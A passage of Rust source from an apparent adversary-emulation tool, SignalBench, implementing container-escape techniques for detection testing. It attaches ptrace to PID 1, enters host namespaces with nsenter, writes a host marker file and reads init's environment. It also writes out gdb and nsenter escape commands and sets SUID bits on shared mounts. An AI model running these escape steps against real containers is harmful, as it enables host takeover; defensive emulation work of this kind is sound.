                        let ps_file = format!("{}/ps_aux.txt", output_dir);
                        if let Ok(mut f) = private_file(&ps_file) {
                            let _ = f.write_all(output.stdout.as_slice());
                            artefacts.push(ps_file);
                        }
                    }
                }
                Err(e) => {
                    findings.push(format!("[EXEC] ps aux - ERROR: {}", e));
                }
            }

            // 2. cat /proc/1/cmdline - PID 1 command line
            info!("[T1611-PIDNS] Executing: cat /proc/1/cmdline");
            let cmdline_output = Command::new("cat").args(["/proc/1/cmdline"]).output().await;

            match cmdline_output {
                Ok(output) => {
                    if output.status.success() {
                        let cmdline = String::from_utf8_lossy(&output.stdout).replace('\0', " ");
                        findings.push(format!("[EXEC] cat /proc/1/cmdline - '{}'", cmdline.trim()));

                        if cmdline.contains("systemd") || cmdline.contains("/sbin/init") {
                            findings.push(
                                "[CRITICAL] PID 1 is host init - shared PID namespace!".to_string(),
                            );
                        }
                    }
                }
                Err(e) => {
                    findings.push(format!("[EXEC] cat /proc/1/cmdline - ERROR: {}", e));
                }
            }

            // 3. ls -la /proc/1 - PID 1 directory
            info!("[T1611-PIDNS] Executing: ls -la /proc/1");
            let ls_proc1 = Command::new("ls").args(["-la", "/proc/1"]).output().await;

            match ls_proc1 {
                Ok(output) => {
                    if output.status.success() {
                        findings.push("[EXEC] ls -la /proc/1 - SUCCESS".to_string());
                        let ls_file = format!("{}/proc_1_listing.txt", output_dir);
                        if let Ok(mut f) = private_file(&ls_file) {
                            let _ = f.write_all(output.stdout.as_slice());
                            artefacts.push(ls_file);
                        }
                    }
                }
                Err(e) => {
                    findings.push(format!("[EXEC] ls -la /proc/1 - ERROR: {}", e));
                }
            }

            // 4. readlink /proc/1/ns/pid - Check PID namespace
            info!("[T1611-PIDNS] Executing: readlink /proc/1/ns/pid");
            let ns_pid1 = Command::new("readlink")
                .args(["/proc/1/ns/pid"])
                .output()
                .await;

            let mut pid1_ns = String::new();
            if let Ok(output) = ns_pid1 {
                if output.status.success() {
                    pid1_ns = String::from_utf8_lossy(&output.stdout).trim().to_string();
                    findings.push(format!("[EXEC] readlink /proc/1/ns/pid - {}", pid1_ns));
                }
            }

            // 5. readlink /proc/self/ns/pid - Check our PID namespace
            info!("[T1611-PIDNS] Executing: readlink /proc/self/ns/pid");
            let ns_self = Command::new("readlink")
                .args(["/proc/self/ns/pid"])
                .output()
                .await;

            if let Ok(output) = ns_self {
                if output.status.success() {
                    let self_ns = String::from_utf8_lossy(&output.stdout).trim().to_string();
                    findings.push(format!("[EXEC] readlink /proc/self/ns/pid - {}", self_ns));
                }
            }

            // Post-escape host access verification.
            //
            // Comparing readlink /proc/1/ns/pid to readlink /proc/self/ns/pid
            // from the same vantage point is unsound: in a normal container
            // both calls return the *container's* PID namespace inode, and in
            // a --pid=host container both calls return the *host's* PID
            // namespace inode, so they always match. The observable
            // consequence of sharing the host PID namespace is instead that
            // the container can see the host's PID 1 (a real init system) and
            // a much larger process table than a typical container affords.
            //
            // We therefore verify against a host baseline by reading
            // /proc/1/comm (host init names: systemd, init, upstart, openrc,
            // sysvinit, launchd) and /proc/1/cmdline (host init paths:
            // /sbin/init, /lib/systemd/systemd, /usr/lib/systemd/systemd) and
            // counting numeric entries under /proc as a process-table proxy.
            // Verification requires both signals: an init-style PID 1 *and* a
            // process count well above the typical container ceiling.
            let comm_output = Command::new("cat").args(["/proc/1/comm"]).output().await;
            let pid1_comm = match comm_output {
                Ok(o) if o.status.success() => {
                    String::from_utf8_lossy(&o.stdout).trim().to_string()
                }
                _ => String::new(),
            };
            findings.push(format!("[EXEC] cat /proc/1/comm - '{}'", pid1_comm));

            let cmdline_re = Command::new("cat").args(["/proc/1/cmdline"]).output().await;
            let pid1_cmdline = match cmdline_re {
                Ok(o) if o.status.success() => {
                    String::from_utf8_lossy(&o.stdout).replace('\0', " ").trim().to_string()
                }
                _ => String::new(),
            };

            let mut visible_pids: usize = 0;
            if let Ok(entries) = std::fs::read_dir("/proc") {
                for entry in entries.flatten() {
                    if let Some(name) = entry.file_name().to_str() {
                        if name.chars().all(|c| c.is_ascii_digit()) {
                            visible_pids += 1;
                        }
                    }
                }
            }
            findings.push(format!(
                "[EXEC] /proc numeric-PID count - {}",
                visible_pids
            ));

            const HOST_INIT_NAMES: &[&str] =
                &["systemd", "init", "upstart", "openrc", "sysvinit", "launchd"];
            const HOST_INIT_PATHS: &[&str] = &[
                "/sbin/init",
                "/lib/systemd/systemd",
                "/usr/lib/systemd/systemd",
                "/usr/sbin/init",
            ];
            const PID_COUNT_THRESHOLD: usize = 50;

            let comm_matches_host =
                !pid1_comm.is_empty() && HOST_INIT_NAMES.iter().any(|n| pid1_comm == *n);
            let cmdline_matches_host = HOST_INIT_PATHS.iter().any(|p| pid1_cmdline.starts_with(p));
            let init_matches_host = comm_matches_host || cmdline_matches_host;
            let pid_count_high = visible_pids > PID_COUNT_THRESHOLD;

            let pidns_result = if init_matches_host && pid_count_high {
                VerificationResult {
                    verified: true,
                    evidence: format!(
                        "PID 1 comm='{}' cmdline='{}' matches host init AND visible PIDs={} > {} (host PID namespace shared)",
                        pid1_comm, pid1_cmdline, visible_pids, PID_COUNT_THRESHOLD
                    ),
                }
            } else {
                VerificationResult {
                    verified: false,
                    evidence: format!(
                        "host PID namespace not confirmed: PID 1 comm='{}' (host-init match={}), cmdline='{}' (host-init match={}), visible PIDs={} (>{} required={})",
                        pid1_comm,
                        comm_matches_host,
                        pid1_cmdline,
                        cmdline_matches_host,
                        visible_pids,
                        PID_COUNT_THRESHOLD,
                        pid_count_high
                    ),
                }
            };
            log_verification(
                "T1611-PIDNS",
                &pidns_result,
                if_escaped("T1611-PIDNS", "Host PID namespace access"),
            );
            if pidns_result.verified {
                findings.push(format!("[VERIFIED] {}", pidns_result.evidence));
            } else {
                findings.push(format!("[UNVERIFIED] {}", pidns_result.evidence));
            }
            // Touch pid1_ns so the existing telemetry capture is retained
            // without dead-code warnings even when the namespace inodes were
            // not used for verification.
            let _ = &pid1_ns;

            // Process enumeration with pstree
            if enumerate_processes {
                // 6. pstree - Process tree
                info!("[T1611-PIDNS] Executing: pstree -p");
                let pstree_output = Command::new("pstree").args(["-p"]).output().await;

                match pstree_output {
                    Ok(output) => {
                        if output.status.success() {
                            findings.push("[EXEC] pstree -p - SUCCESS".to_string());
                            let pstree_file = format!("{}/pstree.txt", output_dir);
                            if let Ok(mut f) = private_file(&pstree_file) {
                                let _ = f.write_all(output.stdout.as_slice());
                                artefacts.push(pstree_file);
                            }
                        }
                    }
                    Err(e) => {
                        findings.push(format!("[EXEC] pstree - ERROR: {}", e));
                    }
                }

                // 7. cat /proc/1/status - PID 1 status
                info!("[T1611-PIDNS] Executing: cat /proc/1/status");
                let status_output = Command::new("cat").args(["/proc/1/status"]).output().await;

                if let Ok(output) = status_output {
                    if output.status.success() {
                        findings.push("[EXEC] cat /proc/1/status - SUCCESS".to_string());
                        let status_file = format!("{}/pid1_status.txt", output_dir);
                        if let Ok(mut f) = private_file(&status_file) {
                            let _ = f.write_all(output.stdout.as_slice());
                            artefacts.push(status_file);
                        }
                    }
                }
            }

            // Attempt ptrace operations (will trigger detection)
            if test_ptrace {
                // 8. strace -p 1 (quick attach) - This will fail but triggers syscall
                info!("[T1611-PIDNS] Executing: timeout 1 strace -p 1");
                let strace_output = Command::new("timeout")
                    .args(["1", "strace", "-p", "1"])
                    .limit(Duration::from_secs(4))
                    .output()
                    .await;

                match strace_output {
                    Ok(output) => {
                        let stderr = String::from_utf8_lossy(&output.stderr);
                        if output.status.success() || stderr.contains("attached") {
                            findings.push(
                                "[CRITICAL] strace -p 1 - ATTACHED (can trace init!)".to_string(),
                            );
                        } else if stderr.contains("Permission denied")
                            || stderr.contains("Operation not permitted")
                        {
                            findings
                                .push("[EXEC] strace -p 1 - BLOCKED (ptrace denied)".to_string());
                        } else {
                            findings.push(format!("[EXEC] strace -p 1 - {}", stderr.trim()));
                        }
                    }
                    Err(e) => {
                        findings.push(format!("[EXEC] strace - ERROR: {}", e));
                    }
                }

                // 9. gdb -p 1 -batch - GDB attach attempt
                info!("[T1611-PIDNS] Executing: timeout 2 gdb -p 1 -batch -ex quit");
                let gdb_output = Command::new("timeout")
                    .args(["2", "gdb", "-p", "1", "-batch", "-ex", "quit"])
                    .current_dir("/")
                    .limit(Duration::from_secs(5))
                    .output()
                    .await;

                match gdb_output {
                    Ok(output) => {
                        let stdout = String::from_utf8_lossy(&output.stdout);
                        let stderr = String::from_utf8_lossy(&output.stderr);
                        if stdout.contains("Attaching") || output.status.success() {
                            findings.push(
                                "[CRITICAL] gdb -p 1 - ATTACHED (can debug init!)".to_string(),
                            );
                        } else if stderr.contains("Permission denied") || stderr.contains("ptrace")
                        {
                            findings.push("[EXEC] gdb -p 1 - BLOCKED (ptrace denied)".to_string());
                        } else {
                            findings.push(format!("[EXEC] gdb -p 1 - {}", stderr.trim()));
                        }
                    }
                    Err(e) => {
                        findings.push(format!("[EXEC] gdb - ERROR: {}", e));
                    }
                }

                // 10. nsenter --target 1 --all -- id
                info!("[T1611-PIDNS] Executing: nsenter --target 1 --all -- id");
                let nsenter_output = Command::new("nsenter")
                    .env("PATH", OTHER_ROOT_PATH)
                    .args(["--target", "1", "--all", "--", "id"])
                    .output()
                    .await;

                let mut nsenter_succeeded = false;
                match nsenter_output {
                    Ok(output) => {
                        let stdout = String::from_utf8_lossy(&output.stdout);
                        let stderr = String::from_utf8_lossy(&output.stderr);
                        if output.status.success() {
                            findings.push(format!(
                                "[CRITICAL] nsenter --target 1 --all - SUCCESS: {}",
                                stdout.trim()
                            ));
                            findings.push(
                                "[ESCAPE] Full namespace escape to host achieved!".to_string(),
                            );
                            nsenter_succeeded = true;
                        } else {
                            findings.push(format!(
                                "[EXEC] nsenter --target 1 --all - BLOCKED: {}",
                                stderr.trim()
                            ));
                        }
                    }
                    Err(e) => {
                        findings.push(format!("[EXEC] nsenter - ERROR: {}", e));
                    }
                }

                // 10b. If nsenter succeeded, create a marker file on the host to prove escape
                let host_marker_path: &str = "/tmp/signalbench_pidns_escape_marker";
                if nsenter_succeeded {
                    info!("[T1611-PIDNS] Creating host marker file via nsenter");
                    let marker_cmd = marker_script(host_marker_path, "SignalBench T1611-PIDNS escape marker");
                    let mut marker_made = false;
                    let marker_output = Command::new("nsenter")
                        .env("PATH", OTHER_ROOT_PATH)
                        .args(["--target", "1", "--all", "--", "sh", "-c", &marker_cmd])
                        .output()
                        .await;

                    match marker_output {
                        Ok(output) => {
                            if output.status.success() {
                                findings.push(format!(
                                    "[ESCAPE] Host marker file created: {}",
                                    host_marker_path
                                ));
                                findings.push(
                                    "[ESCAPE] Container escape to host filesystem CONFIRMED!"
                                        .to_string(),
                                );
                                artefacts.push(host_marker_path.to_string());
                                marker_made = true;
                                info!("[T1611-PIDNS] [CRITICAL] Marker file created on host via nsenter");
                            } else {
                                let stderr = String::from_utf8_lossy(&output.stderr);
                                findings.push(format!(
                                    "[EXEC] marker creation - BLOCKED: {}",
                                    stderr.trim()
                                ));
                            }
                        }
                        Err(e) => {
                            findings.push(format!("[EXEC] marker creation - ERROR: {}", e));
                        }
                    }

                    // Verify marker file exists (only one the run made is read)
                    if marker_made {
                        let verify_output = Command::new("nsenter")
                            .env("PATH", OTHER_ROOT_PATH)
                            .args(["--target", "1", "--all", "--", "cat", host_marker_path])
                            .output()
                            .await;

                        if let Ok(output) = verify_output {
                            if output.status.success() {
                                let content = String::from_utf8_lossy(&output.stdout);
                                findings.push(format!(
                                    "[VERIFIED] Host marker content: {}",
                                    content.trim()
                                ));
                                debug!("[T1611-PIDNS] Marker file verified on host");
                            }
                        }
                    }
                }

                // 11. cat /proc/1/environ - Read PID 1 environment
                info!("[T1611-PIDNS] Executing: cat /proc/1/environ");
                let environ_output = Command::new("cat").args(["/proc/1/environ"]).output().await;

                match environ_output {
                    Ok(output) => {
                        if output.status.success() {
                            let env_count = output.stdout.split(|&b| b == 0).count();
                            findings.push(format!(
                                "[CRITICAL] cat /proc/1/environ - SUCCESS ({} vars)",
                                env_count
                            ));
                            findings.push(
                                "[WARNING] Can read host init environment variables!".to_string(),
                            );
                        } else {
                            findings.push("[EXEC] cat /proc/1/environ - BLOCKED".to_string());
                        }
                    }
                    Err(e) => {
                        findings.push(format!("[EXEC] cat /proc/1/environ - ERROR: {}", e));
                    }
                }
            }

            // Detect --pid=host by examining /proc
            let mut host_pidns = false;
            let mut host_processes = Vec::new();

            debug!("[T1611-PIDNS] Enumerating /proc for PID namespace detection");

            if let Ok(entries) = fs::read_dir("/proc") {
                for entry in entries.flatten() {
                    let name = entry.file_name();
                    let name_str = name.to_string_lossy();

                    // Check if it's a PID directory
                    if name_str.chars().all(|c| c.is_ascii_digit()) {
                        // Read process name
                        let comm_path = format!("/proc/{}/comm", name_str);
                        if let Ok(comm) = fs::read_to_string(&comm_path) {
                            let comm = comm.trim();

                            // Host-only processes indicate shared PID namespace
                            let host_indicators = [
                                "systemd",
                                "init",
                                "kthreadd",
                                "dockerd",
                                "containerd",
                                "sshd",
                                "cron",
                                "rsyslogd",
                                "journald",
                                "udevd",
                                "NetworkManager",
                                "polkitd",
                                "dbus-daemon",
                            ];

                            for indicator in &host_indicators {
                                if comm.contains(indicator) {
                                    host_pidns = true;
                                    host_processes.push(format!("{}: {}", name_str, comm));
                                    debug!(
                                        "[T1611-PIDNS] Found host process: {} ({})",
                                        comm, name_str
                                    );
                                }
                            }
                        }
                    }
                }
            }

            if host_pidns {
                findings.push("[CRITICAL] Host PID namespace detected (--pid=host)".to_string());
                findings.push(format!(
                    "[INFO] {} host-specific processes visible",
                    host_processes.len()
                ));
                info!("[T1611-PIDNS] [CRITICAL] Host PID namespace sharing detected");

                // List some host processes
                for proc in host_processes.iter().take(10) {
                    findings.push(format!("  Host process: {}", proc));
                }
            } else {
                findings.push(
                    "[SAFE] Limited process visibility - appears to be isolated PID namespace"
                        .to_string(),
                );
            }

            // Check for ptrace tools
            let ptrace_tools = [
                ("/usr/bin/gdb", "gdb - GNU Debugger"),
                ("/usr/bin/strace", "strace - System call tracer"),
                ("/usr/bin/ltrace", "ltrace - Library call tracer"),
                ("/usr/bin/ptrace", "ptrace utility"),
            ];

            for (path, desc) in &ptrace_tools {
                if Path::new(path).exists() {
                    findings.push(format!("[INFO] Ptrace tool available: {}", desc));
                    debug!("[T1611-PIDNS] Found ptrace tool: {}", path);
                }
            }

            // Generate escape simulation commands
            if has_sys_ptrace && host_pidns {
                let escape_file = format!("{}/ptrace_escape_commands.txt", output_dir);
                if let Ok(mut f) = private_file(&escape_file) {
                    let commands = r#"# SignalBench T1611-PIDNS - Host PID Namespace Escape Commands
# These commands demonstrate the escape technique - NOT for malicious use

# 1. Find a target host process
ps aux | grep -E "(sshd|cron|dockerd)"

# 2. Attach to the process with gdb (requires CAP_SYS_PTRACE)
# gdb -p <HOST_PID>

# 3. Inject shellcode or execute commands
# (gdb) call system("/bin/bash -c 'id > /tmp/pwned'")

# 4. Alternative: Use process_vm_writev for direct memory injection
# Requires writing custom injector code

# 5. Using nsenter to enter host namespaces (if available)
# nsenter -t 1 -m -u -i -n -p /bin/bash

# Real attacker would:
# - Inject reverse shell into a host process
# - Modify process memory to escalate privileges
# - Install persistence mechanisms on the host
"#;
                    let _ = f.write_all(commands.as_bytes());
                    artefacts.push(escape_file);
                    findings.push("[INFO] Escape simulation commands written".to_string());
                }
            }

            // Check PID namespace of current process vs PID 1
            if let Ok(self_pidns) = fs::read_link("/proc/self/ns/pid") {
                if let Ok(init_pidns) = fs::read_link("/proc/1/ns/pid") {
                    debug!(
                        "[T1611-PIDNS] Self PID ns: {:?}, Init PID ns: {:?}",
                        self_pidns, init_pidns
                    );
                    if self_pidns == init_pidns {
                        findings.push("[CRITICAL] PID namespace matches host (proc/1)".to_string());
                        host_pidns = true;
                    } else {
                        findings.push("[INFO] PID namespace differs from host".to_string());
                    }
                }
            }

            // Write process list if shared namespace
            if enumerate_processes && host_pidns {
                let ps_output = Command::new("ps").args(["auxww"]).output().await;

                if let Ok(output) = ps_output {
                    if output.status.success() {
                        let ps_file = format!("{}/process_list.txt", output_dir);
                        if let Ok(mut f) = private_file(&ps_file) {
                            let _ = f.write_all(&output.stdout);
                            artefacts.push(ps_file);
                        }
                    }
                }
            }

            // Write findings report
            let report_file = format!("{}/pidns_escape_report.txt", output_dir);
            if let Ok(mut f) = private_file(&report_file) {
                let container_env = detect_container_environment_with_prefix("T1611-PIDNS");
                let report = format!(
                    "SignalBench T1611-PIDNS - Host PID Namespace Escape Report\n{}\n\nContainer Environment:\n  Is Container: {}\n  Runtime: {:?}\n\nCapabilities:\n  CAP_SYS_PTRACE: {}\n  CAP_SYS_ADMIN: {}\n\nPID Namespace:\n  Host PID namespace shared: {}\n  Host processes found: {}\n\nFindings:\n{}\n",
                    "=".repeat(60),
                    container_env.is_container,
                    container_env.runtime,
                    has_sys_ptrace,
                    has_sys_admin,
                    host_pidns,
                    host_processes.len(),
                    findings.join("\n")
                );
                let _ = f.write_all(report.as_bytes());
                artefacts.push(report_file);
            }

            let escape_possible = has_sys_ptrace && host_pidns;
            let message = if escape_possible {
                format!("Host PID namespace escape possible - CAP_SYS_PTRACE + --pid=host detected with {} host processes visible", host_processes.len())
            } else if host_pidns {
                "Host PID namespace shared but CAP_SYS_PTRACE not available - limited escape potential".to_string()
            } else {
                "Host PID namespace escape not feasible - isolated PID namespace".to_string()
            };
            let message = host_qualified_verdict(
                detect_container_environment_with_prefix("T1611-PIDNS").is_container,
                message,
            );

            info!("[T1611-PIDNS] Technique complete: {}", message);

            Ok(SimulationResult {
                technique_id: self.info().id,
                success: true,
                message,
                artifacts: artefacts,
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artefacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            debug!(
                "[T1611-PIDNS] Starting cleanup of {} artefacts",
                artefacts.len()
            );

            let mut errors: Vec<String> = Vec::new();
            for artefact in artefacts {
                let removed = if artefact == "/tmp/signalbench_pidns_escape_marker" {
                    let how = ["nsenter", "--target", "1", "--all", "--"];
                    remove_host_marker("[T1611-PIDNS]", &how, artefact).await
                } else {
                    remove_artifacts(&[artefact])
                };
                if let Err(e) = removed {
                    warn!("[T1611-PIDNS] {e}");
                    errors.push(e);
                }
            }
            if !errors.is_empty() {
                return Err(format!("[T1611-PIDNS] Cleanup incomplete: {}", errors.join("; ")));
            }

            info!("[T1611-PIDNS] Cleanup complete");
            Ok(())
        })
    }
}

// =============================================================================
// T1611-SUID: SUID Privilege Escalation Escape
// =============================================================================

/// Whether T1611-SUID may make its setuid test file in the top directory of
/// a shared mount: one that is root's (or the caller's) alone.
fn shared_suid_target(mount: &str) -> Result<(), String> {
    trusted_dir(Path::new(mount)).map(|_| ())
}

/// SUID privilege escalation escape technique based on Unit42 research.
/// Creates executable files and sets SUID bit via chmod u+s to enable
/// privilege escalation from container to host when directories are shared.
pub struct SuidPrivilegeEscape {}

#[async_trait]
impl AttackTechnique for SuidPrivilegeEscape {
    fn info(&self) -> Technique {
        Technique {
            id: "T1611-SUID".to_string(),
            name: "SUID Privilege Escalation Escape".to_string(),
            description: "Container escape via SUID bit manipulation on shared directories. Executes chmod u+s on binaries in /tmp and shared mount points to enable privilege escalation. When a container runs as root in the same user namespace as the host, SUID bits set inside the container persist outside. Based on Unit42 container breakout research.".to_string(),
            category: "privilege_escalation".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "output_dir".to_string(),
                    description: "Directory for SUID escape artefacts".to_string(),
                    required: false,
                    default: Some("/tmp/signalbench_suid_escape".to_string()),
                },
                TechniqueParameter {
                    name: "test_shared_dirs".to_string(),
                    description: "Test SUID on potential shared directories".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
            ],
            detection: "Monitor for: chmod u+s or chmod 4755 commands from containers, SUID bit changes on files in shared directories, execution of SUID binaries by non-root users, file creation followed by chmod in /tmp or mounted volumes.".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["root".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let output_dir = config
                .parameters
                .get("output_dir")
                .cloned()
                .unwrap_or_else(|| "/tmp/signalbench_suid_escape".to_string());

            let test_shared_dirs = config
                .parameters
                .get("test_shared_dirs")
                .map(|v| v.to_lowercase() == "true")
                .unwrap_or(true);

            debug!("[T1611-SUID] Starting SUID Privilege Escalation Escape technique");
            debug!("[T1611-SUID] Output directory: {}", output_dir);
            debug!("[T1611-SUID] Test shared directories: {}", test_shared_dirs);

            let mut artefacts = Vec::new();
            let mut findings = Vec::new();

            // Detect container environment
            let container_env = detect_container_environment_with_prefix("T1611-SUID");
            debug!(
                "[T1611-SUID] Container detection: is_container={}, runtime={:?}",
                container_env.is_container, container_env.runtime
            );

            if dry_run {
                info!("[DRY RUN] Would perform SUID Privilege Escalation Escape:");
                info!("[DRY RUN] - Check user namespace configuration");
                info!("[DRY RUN] - Execute: id (check if running as root)");
                info!(
                    "[DRY RUN] - Create test binary: {}/signalbench_suid_test",
                    output_dir
                );
                info!(
                    "[DRY RUN] - Execute: chmod u+s {}/signalbench_suid_test",
                    output_dir
                );
                info!(
                    "[DRY RUN] - Execute: chmod 4755 {}/signalbench_suid_test",
                    output_dir
                );
                info!("[DRY RUN] - Execute: ls -la to verify SUID bit");
                info!("[DRY RUN] - Test on shared mount directories");
                info!("[DRY RUN] - Write findings to: {}", output_dir);

                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: "DRY RUN: Would perform SUID privilege escalation escape".to_string(),
                    artifacts: vec![output_dir],
                    cleanup_required: false,
                });
            }

            // Create output directory
            debug!("[T1611-SUID] Creating output directory: {}", output_dir);
            let output_dir = private_output_dir("[T1611-SUID]", &output_dir)?;
            artefacts.push(output_dir.clone());

            // =========================================================
            // Check prerequisites for SUID escape
            // =========================================================

            // 1. Check if running as root
            info!("[T1611-SUID] Executing: id");
            let id_output = Command::new("id").output().await;

            let mut is_root = false;
            match id_output {
                Ok(output) => {
                    let stdout = String::from_utf8_lossy(&output.stdout);
                    findings.push(format!("[EXEC] id - {}", stdout.trim()));
                    debug!("[T1611-SUID] id output: {}", stdout.trim());

                    if stdout.contains("uid=0") || stdout.contains("(root)") {
                        is_root = true;
                        findings
                            .push("[CRITICAL] Running as root - SUID escape possible".to_string());
                        info!("[T1611-SUID] Running as root - SUID bit manipulation possible");
                    } else {
                        findings
                            .push("[INFO] Not running as root - SUID escape limited".to_string());
                    }
                }
                Err(e) => {
                    findings.push(format!("[EXEC] id - ERROR: {}", e));
                }
            }

            // 2. Check user namespace configuration
            info!("[T1611-SUID] Checking user namespace configuration");
            let self_userns = fs::read_link("/proc/self/ns/user");
            let init_userns = fs::read_link("/proc/1/ns/user");

            let mut same_userns = false;
            match (self_userns, init_userns) {
                (Ok(self_ns), Ok(init_ns)) => {
                    debug!(
                        "[T1611-SUID] Self user ns: {:?}, Init user ns: {:?}",
                        self_ns, init_ns
                    );
                    if self_ns == init_ns {
                        same_userns = true;
                        findings.push("[CRITICAL] Same user namespace as host - SUID bits persist outside container".to_string());
                        info!("[T1611-SUID] Same user namespace as host detected");
                    } else {
                        findings.push(
                            "[INFO] Different user namespace - SUID bits may not persist on host"
                                .to_string(),
                        );
                    }
                }
                _ => {
                    findings.push(
                        "[INFO] Could not determine user namespace configuration".to_string(),
                    );
                }
            }

            // =========================================================
            // Create and manipulate SUID binaries
            // =========================================================

            // 3. Create a test SUID binary (simple shell wrapper)
            let suid_binary_path = format!("{}/signalbench_suid_test", output_dir);
            let suid_script_content = r#"#!/bin/sh
# SignalBench T1611-SUID test binary
# This script demonstrates SUID privilege escalation
echo "SignalBench SUID test - running as: $(id)"
echo "Effective UID: $(id -u)"
echo "Real UID: $(id -ru)"
"#;

            info!(
                "[T1611-SUID] Creating SUID test binary: {}",
                suid_binary_path
            );
            debug!("[T1611-SUID] Writing SUID test script content");

            match write_private(&suid_binary_path, suid_script_content) {
                Ok(_) => {
                    findings.push(format!("[EXEC] Created test binary: {}", suid_binary_path));
                    artefacts.push(suid_binary_path.clone());

                    // Make it executable first
                    info!("[T1611-SUID] Executing: chmod +x {}", suid_binary_path);
                    let chmod_x = Command::new("chmod")
                        .args(["+x", &suid_binary_path])
                        .output()
                        .await;

                    if let Ok(output) = chmod_x {
                        if output.status.success() {
                            debug!("[T1611-SUID] Made binary executable");
                        }
                    }

                    // 4. Set SUID bit using chmod u+s (Unit42 method)
                    info!("[T1611-SUID] Executing: chmod u+s {}", suid_binary_path);
                    let chmod_suid = Command::new("chmod")
                        .args(["u+s", &suid_binary_path])
                        .output()
                        .await;

                    match chmod_suid {
                        Ok(output) => {
                            let stderr = String::from_utf8_lossy(&output.stderr);
                            if output.status.success() {
                                findings.push(
                                    "[CRITICAL] chmod u+s - SUCCESS (SUID bit set!)".to_string(),
                                );
                                info!("[T1611-SUID] [CRITICAL] SUID bit set successfully via chmod u+s");
                            } else {
                                findings
                                    .push(format!("[EXEC] chmod u+s - FAILED: {}", stderr.trim()));
                            }
                        }
                        Err(e) => {
                            findings.push(format!("[EXEC] chmod u+s - ERROR: {}", e));
                        }
                    }

                    // 5. Also try chmod 4755 (alternative SUID method)
                    let suid_binary_path_alt = format!("{}/signalbench_suid_test_4755", output_dir);
                    if write_private(&suid_binary_path_alt, suid_script_content).is_ok() {
                        artefacts.push(suid_binary_path_alt.clone());

                        info!(
                            "[T1611-SUID] Executing: chmod 4755 {}",
                            suid_binary_path_alt
                        );
                        let chmod_4755 = Command::new("chmod")
                            .args(["4755", &suid_binary_path_alt])
                            .output()
                            .await;

                        match chmod_4755 {
                            Ok(output) => {
                                let stderr = String::from_utf8_lossy(&output.stderr);
                                if output.status.success() {
                                    findings.push(
                                        "[CRITICAL] chmod 4755 - SUCCESS (SUID bit set!)"
                                            .to_string(),
                                    );
                                    info!("[T1611-SUID] [CRITICAL] SUID bit set successfully via chmod 4755");
                                } else {
                                    findings.push(format!(
                                        "[EXEC] chmod 4755 - FAILED: {}",
                                        stderr.trim()
                                    ));
                                }
                            }
                            Err(e) => {
                                findings.push(format!("[EXEC] chmod 4755 - ERROR: {}", e));
                            }
                        }
                    }

                    // 6. Verify SUID bit with ls -la
                    info!("[T1611-SUID] Executing: ls -la {}", output_dir);
                    let ls_output = Command::new("ls").args(["-la", &output_dir]).output().await;

                    match ls_output {
                        Ok(output) => {
                            let stdout = String::from_utf8_lossy(&output.stdout);
                            findings.push("[EXEC] ls -la - Verifying SUID bits:".to_string());
                            for line in stdout.lines() {
                                if line.contains("signalbench_suid") {
                                    findings.push(format!("  {}", line));
                                    debug!("[T1611-SUID] File listing: {}", line);

                                    // Check if SUID bit is visible (s in permissions)
                                    if line.contains("rws") || line.contains("rwS") {
                                        findings.push(
                                            "[VERIFIED] SUID bit confirmed in file permissions"
                                                .to_string(),
                                        );
                                        info!("[T1611-SUID] SUID bit verified in file listing");
                                    }
                                }
                            }

                            // Save full listing
                            let ls_file = format!("{}/ls_output.txt", output_dir);
                            if let Ok(mut f) = private_file(&ls_file) {
                                let _ = f.write_all(output.stdout.as_slice());
                                artefacts.push(ls_file);
                            }
                        }
                        Err(e) => {
                            findings.push(format!("[EXEC] ls -la - ERROR: {}", e));
                        }
                    }

                    // 7. Use stat to show detailed permissions
                    info!("[T1611-SUID] Executing: stat {}", suid_binary_path);
                    let stat_output = Command::new("stat")
                        .args([&suid_binary_path])
                        .output()
                        .await;

                    if let Ok(output) = stat_output {
                        if output.status.success() {
                            let stdout = String::from_utf8_lossy(&output.stdout);
                            findings.push(format!(
                                "[EXEC] stat - {}",
                                stdout.lines().next().unwrap_or("")
                            ));
                            debug!("[T1611-SUID] stat output: {}", stdout);
                        }
                    }
                }
                Err(e) => {
                    findings.push(format!("[EXEC] Failed to create test binary: {}", e));
                    warn!("[T1611-SUID] Could not create test binary: {}", e);
                }
            }

            // =========================================================
            // Test on shared mount directories
            // =========================================================

            if test_shared_dirs && is_root {
                debug!("[T1611-SUID] Testing SUID on potential shared directories");

                // Enumerate mounts to find potential shared directories
                let mounts = enumerate_mounts_with_prefix("T1611-SUID");

                // Look for bind mounts or host directories
                let shared_candidates: Vec<&MountInfo> = mounts
                    .iter()
                    .filter(|m| {
                        // Look for potential shared directories
                        m.target.starts_with("/mnt")
                            || m.target.starts_with("/host")
                            || m.target.starts_with("/shared")
                            || m.target.starts_with("/data")
                            || (m.source.starts_with("/") && !m.source.starts_with("/dev"))
                    })
                    .collect();

                for mount in shared_candidates.iter().take(3) {
                    let test_path = format!("{}/signalbench_suid_shared_test", mount.target);
                    info!(
                        "[T1611-SUID] Testing SUID on shared mount: {}",
                        mount.target
                    );
                    debug!("[T1611-SUID] Creating test file at: {}", test_path);
                    // Root's chmod goes by path: where another user can swap
                    // the file for a link, it would make bash setuid root.
                    if let Err(e) = shared_suid_target(&mount.target) {
                        findings.push(format!(
                            "[INFO] SUID test not made on shared mount {}: {e}",
                            mount.target
                        ));
                        continue;
                    }

                    // Try to create and chmod in shared directory
                    if write_private(&test_path, suid_script_content).is_ok() {
                        artefacts.push(test_path.clone());

                        let _ = Command::new("chmod")
                            .args(["+x", &test_path])
                            .output()
                            .await;

                        info!("[T1611-SUID] Executing: chmod u+s {}", test_path);
                        let chmod_shared = Command::new("chmod")
                            .args(["u+s", &test_path])
                            .output()
                            .await;

                        if let Ok(output) = chmod_shared {
                            if output.status.success() {
                                findings.push(format!(
                                    "[CRITICAL] chmod u+s on shared mount {} - SUCCESS",
                                    mount.target
                                ));
                                findings.push("[ESCAPE] SUID binary created in shared directory - host escape possible!".to_string());
